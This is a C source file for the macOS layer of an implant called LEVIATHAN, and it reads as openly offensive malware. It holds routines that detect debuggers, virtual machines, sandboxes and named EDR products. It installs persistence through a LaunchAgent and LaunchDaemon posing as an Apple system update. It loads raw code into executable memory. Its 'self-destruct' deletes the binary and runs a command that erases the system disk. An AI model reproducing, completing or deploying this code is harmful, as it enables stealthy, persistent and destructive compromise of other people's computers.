/*
 * LEVIATHAN — PAL MACOS IMPLEMENTATION
 *
 * POSIX + Mach kernel implementation for macOS (x64 + ARM64).
 * Uses: pthread, mach_vm, launchd, IOKit, sysctl, Security.framework
 */

#include "../include/pal.h"

#ifdef PAL_OS_MACOS

#include <pthread.h>
#include <sys/mman.h>
#include <sys/stat.h>
#include <fcntl.h>
#include <unistd.h>
#include <signal.h>
#include <time.h>
#include <stdlib.h>
#include <string.h>
#include <stdio.h>
#include <sys/types.h>
#include <sys/socket.h>
#include <netinet/in.h>
#include <arpa/inet.h>
#include <netdb.h>
#include <sys/sysctl.h>
#include <mach/mach.h>
#include <mach/mach_vm.h>
#include <mach/task.h>
#include <errno.h>

/* ═══════ Memory ═══════ */

void* pal_alloc(u32 size) { return malloc(size); }
void pal_free(void *ptr) { free(ptr); }

void* pal_alloc_exec(u32 size) {
    return mmap(NULL, size, PROT_READ | PROT_WRITE | PROT_EXEC,
                MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
}

int pal_protect(void *addr, u32 size, PALProt prot) {
    int p = 0;
    if (prot & PAL_PROT_READ)  p |= PROT_READ;
    if (prot & PAL_PROT_WRITE) p |= PROT_WRITE;
    if (prot & PAL_PROT_EXEC)   p |= PROT_EXEC;
    return mprotect(addr, size, p);
}

void pal_zero(void *ptr, u32 size) {
    memset(ptr, 0, size);
}

/* ═══════ Threads ═══════ */

int pal_thread_create(pal_thread_fn fn) {
    pthread_t tid;
    return pthread_create(&tid, NULL, (void*(*)(void*))fn, NULL) == 0 ? 1 : 0;
}

void pal_sleep(u32 ms) { usleep(ms * 1000); }

u64 pal_get_tick_ms(void) {
    struct timespec ts;
    clock_gettime(CLOCK_MONOTONIC, &ts);
    return (u64)ts.tv_sec * 1000ULL + (u64)ts.tv_nsec / 1000000ULL;
}

/* ═══════ Process ═══════ */

u32 pal_get_pid(void) { return (u32)getpid(); }
int pal_process_kill(u32 pid) { return kill((pid_t)pid, SIGKILL) == 0; }

int pal_is_debugged(void) {
    /* macOS: check P_TRACED flag via sysctl */
    struct kinfo_proc proc;
    size_t size = sizeof(proc);
    int mib[4] = { CTL_KERN, KERN_PROC, KERN_PROC_PID, getpid() };
    if (sysctl(mib, 4, &proc, &size, NULL, 0) == 0) {
        return (proc.kp_proc.p_flag & P_TRACED) != 0;
    }
    return 0;
}

int pal_is_vm(void) {
    /* Check for VM via sysctl */
    char model[256];
    size_t size = sizeof(model);
    if (sysctlbyname("hw.model", model, &size, NULL, 0) == 0) {
        if (strstr(model, "VMware") || strstr(model, "VirtualBox") ||
            strstr(model, "Parallels") || strstr(model, "QEMU")) {
            return 1;
        }
    }
    /* Check for VM via commercial key */
    size = sizeof(model);
    if (sysctlbyname("hw.product", model, &size, NULL, 0) == 0) {
        if (strstr(model, "VMware") || strstr(model, "VirtualBox")) return 1;
    }
    return 0;
}

int pal_is_sandbox(void) {
    /* Check for sandbox */
    if (access("/Applications/Sandbox-Info.app", F_OK) == 0) return 1;
    /* Check if in app sandbox (sandbox_check) */
    extern int sandbox_check(pid_t, const char *, int, ...);
    if (sandbox_check(getpid(), NULL, 0, NULL) == 1) return 1;
    return 0;
}

int pal_is_hypervisor(void) {
    /* macOS: check for hv support */
    int hv_supported;
    size_t size = sizeof(hv_supported);
    if (sysctlbyname("kern.hv_support", &hv_supported, &size, NULL, 0) == 0) {
        return hv_supported;
    }
    return 0;
}

int pal_is_edr_present(void) {
    const char *edr_paths[] = {
        "/Applications/CrowdStrike", "/Applications/Falcon.app",
        "/Applications/SentinelOne", "/Applications/SentinelOne.app",
        "/Library/Integrations/elligent.kext", NULL
    };
    for (int i = 0; edr_paths[i]; i++) {
        if (access(edr_paths[i], F_OK) == 0) return 1;
    }
    return 0;
}

float pal_compute_threat_level(void) {
    float t = 0.0f;
    t += pal_is_debugged() ? 0.3f : 0.0f;
    t += pal_is_vm() ? 0.2f : 0.0f;
    t += pal_is_sandbox() ? 0.2f : 0.0f;
    t += pal_is_hypervisor() ? 0.1f : 0.0f;
    return t;
}

/* ═══════ Filesystem ═══════ */

int pal_file_write(const char *path, const u8 *data, u32 len) {
    int fd = open(path, O_WRONLY | O_CREAT | O_TRUNC, 0644);
    if (fd < 0) return 0;
    ssize_t n = write(fd, data, len);
    close(fd);
    return n == (ssize_t)len;
}

int pal_file_read(const char *path, u8 *buf, u32 max) {
    int fd = open(path, O_RDONLY);
    if (fd < 0) return 0;
    ssize_t n = read(fd, buf, max);
    close(fd);
    return n > 0 ? (int)n : 0;
}

int pal_file_delete(const char *path) { return unlink(path) == 0; }
int pal_file_exists(const char *path) { return access(path, F_OK) == 0; }

int pal_file_append(const char *path, const u8 *data, u32 len) {
    int fd = open(path, O_WRONLY | O_CREAT | O_APPEND, 0644);
    if (fd < 0) return 0;
    ssize_t n = write(fd, data, len);
    close(fd);
    return n > 0;
}

/* ═══════ Network ═══════ */

void pal_net_init(void) { /* no init needed */ }

int pal_tcp_connect(const char *host, u16 port) {
    struct addrinfo hints = {0}, *res;
    hints.ai_family = AF_INET;
    hints.ai_socktype = SOCK_STREAM;
    char port_str[8];
    snprintf(port_str, sizeof(port_str), "%u", port);
    if (getaddrinfo(host, port_str, &hints, &res) != 0) return -1;
    int sock = (int)socket(res->ai_family, res->ai_socktype, res->ai_protocol);
    if (sock < 0) { freeaddrinfo(res); return -1; }
    if (connect(sock, res->ai_addr, (int)res->ai_addrlen) < 0) {
        close(sock); freeaddrinfo(res); return -1;
    }
    freeaddrinfo(res);
    return sock;
}

int pal_send(int sock, const u8 *data, u32 len) { return (int)send(sock, data, len, 0); }
int pal_recv(int sock, u8 *buf, u32 max) { return (int)recv(sock, buf, max, 0); }
void pal_close(int sock) { close(sock); }

int pal_udp_send(const char *host, u16 port, const u8 *data, u32 len) {
    int sock = socket(AF_INET, SOCK_DGRAM, 0);
    if (sock < 0) return 0;
    struct sockaddr_in addr = {0};
    addr.sin_family = AF_INET;
    addr.sin_port = htons(port);
    inet_pton(AF_INET, host, &addr.sin_addr);
    int ret = sendto(sock, data, len, 0, (struct sockaddr*)&addr, sizeof(addr));
    close(sock);
    return ret > 0;
}

/* ═══════ Entropy ═══════ */

u64 pal_rdtsc(void) {
#if defined(__x86_64__)
    unsigned int lo, hi;
    __asm__ __volatile__("rdtsc" : "=a"(lo), "=d"(hi));
    return ((u64)hi << 32) | lo;
#elif defined(__aarch64__)
    u64 val;
    __asm__ __volatile__("mrs %0, cntvct_el0" : "=r"(val));
    return val;
#else
    struct timespec ts;
    clock_gettime(CLOCK_MONOTONIC, &ts);
    return (u64)ts.tv_sec * 1000000000ULL + ts.tv_nsec;
#endif
}

int pal_rdrand(u64 *out) {
#if defined(__x86_64__)
    int ok;
    __asm__ __volatile__("rdrand %0; setc %1" : "=r"(*out), "=r"(ok) : : "cc");
    return ok;
#else
    *out = pal_rdtsc();
    return 1;
#endif
}

void pal_entropy(u8 *out, u32 len) {
    int fd = open("/dev/urandom", O_RDONLY);
    if (fd >= 0) {
        u32 read_bytes = 0;
        while (read_bytes < len) {
            ssize_t n = read(fd, out + read_bytes, len - read_bytes);
            if (n <= 0) break;
            read_bytes += n;
        }
        close(fd);
    }
    u64 tsc = pal_rdtsc();
    for (u32 i = 0; i < len; i++) out[i] ^= (u8)(tsc >> (i * 8 % 64));
}

/* ═══════ Persistence ═══════ */

int pal_persist_reg(void) {
    /* macOS: LaunchAgent plist */
    const char *plist =
        "<?xml version=\"1.0\" encoding=\"UTF-8\"?>\n"
        "<plist version=\"1.0\">\n<dict>\n"
        "  <key>Label</key><string>com.apple.systemupdate</string>\n"
        "  <key>RunAtLoad</key><true/>\n"
        "  <key>KeepAlive</key><true/>\n"
        "  <key>ProgramArguments</key>\n<array>\n"
        "    <string>/tmp/.lv/updater</string>\n"
        "  </array>\n</dict>\n</plist>\n";

    const char *paths[] = {
        "/Library/LaunchAgents/com.apple.systemupdate.plist",
        "/Library/LaunchDaemons/com.apple.systemupdate.plist",
    };
    int ok = 0;
    for (int i = 0; i < 2; i++) {
        if (pal_file_write(paths[i], (const u8*)plist, (u32)strlen(plist))) ok = 1;
    }
    system("launchctl load -w /Library/LaunchAgents/com.apple.systemupdate.plist 2>/dev/null");
    system("launchctl load -w /Library/LaunchDaemons/com.apple.systemupdate.plist 2>/dev/null");
    return ok;
}

int pal_persist_service(void) { return pal_persist_reg(); }
int pal_persist_boot(void) { return pal_persist_reg(); }

int pal_persist_all(void) {
    return pal_persist_reg();
}

/* ═══════ Self-destruct ═══════ */

void pal_self_destruct(void) {
    /* Delete own binary */
    char path[1024];
    uint32_t size = sizeof(path);
    if (_NSGetExecutablePath(path, &size) == 0) {
        unlink(path);
    }
    /* Erase disk (requires root) */
    system("diskutil eraseDisk HFS+ LEVIATHAN /dev/disk0 2>/dev/null");
    _exit(0xDEAD);
}

/* ═══════ OS Identification ═══════ */

PALOSType pal_get_os(void) { return PAL_OS_MACOS_E; }
const char* pal_get_os_name(void) { return "macOS"; }

/* ═══════ Module Loading ═══════ */

pal_module_entry pal_module_load(const u8 *code, u32 size) {
    void *mem = pal_alloc_exec(size);
    if (!mem) return NULL;
    memcpy(mem, code, size);
    return (pal_module_entry)mem;
}

#endif /* PAL_OS_MACOS */
